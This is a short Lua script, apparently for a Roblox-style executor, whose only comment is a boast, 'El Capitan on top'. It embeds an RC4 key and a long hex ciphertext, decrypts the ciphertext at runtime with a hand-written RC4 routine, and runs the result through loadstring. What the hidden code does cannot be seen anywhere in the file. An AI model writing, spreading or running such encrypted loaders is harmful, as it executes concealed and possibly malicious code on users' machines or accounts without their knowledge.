--[[ ⚓ El Capitan on top ]]
local k="b5f8330f394aabfda4267a9315e29d2ee6c9fcd857420054830457067fc57b20"
local d="e3fef607acf9f8dcc4df096bc59ebb90dd51de5c242cf4cbcc61ed7c7c4f4ef8011a11a7acb257494214598eace439d73700c97efd7ae0c95a59b03dd78c3204166631cc8874be3c4f01459c8a85855394f045e6969dc38e453cfb163550e8e8a49f52735ee919b0b6c3b4c253203f2f5cb15aa3f0f0d75e9678e7b6fcd51aa5d9bf335ea7f79031da72139b359e3b75caf17b0196b130c659499db27a40926413337cfae5c60305de5c2c984062cd214ee4be1b31d53f50c076971a1081ce736b9cbd5e3a3111150f372c602fda22731d0c982e8b360e8d281008da457d5e9ccc21a9312bcc2f49020e0e6671ebdef72c56fd80b1a22a7e934139092679423d4b350d77636545a33bf4673b3418df8e72d7e3ce1298c06cb3c80c4398a7ee2e1107e243aab0d3b1f35f21ddfc94e8776a8214c701eb2d8ab846fbe4967542427b964fce804d52febffb8cebfc8a80d1f5ce8777fb32ec99245e0f69a20171bf699d5fe31efe11864013fbe58ba708a9af8816a72aec3d6d79e8c96279b90afd8deda3b97bf844429a487b77bdf46b5d10bf595d983b8f018e96e891321a442dcb829ec0232218990a38a9eed6"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
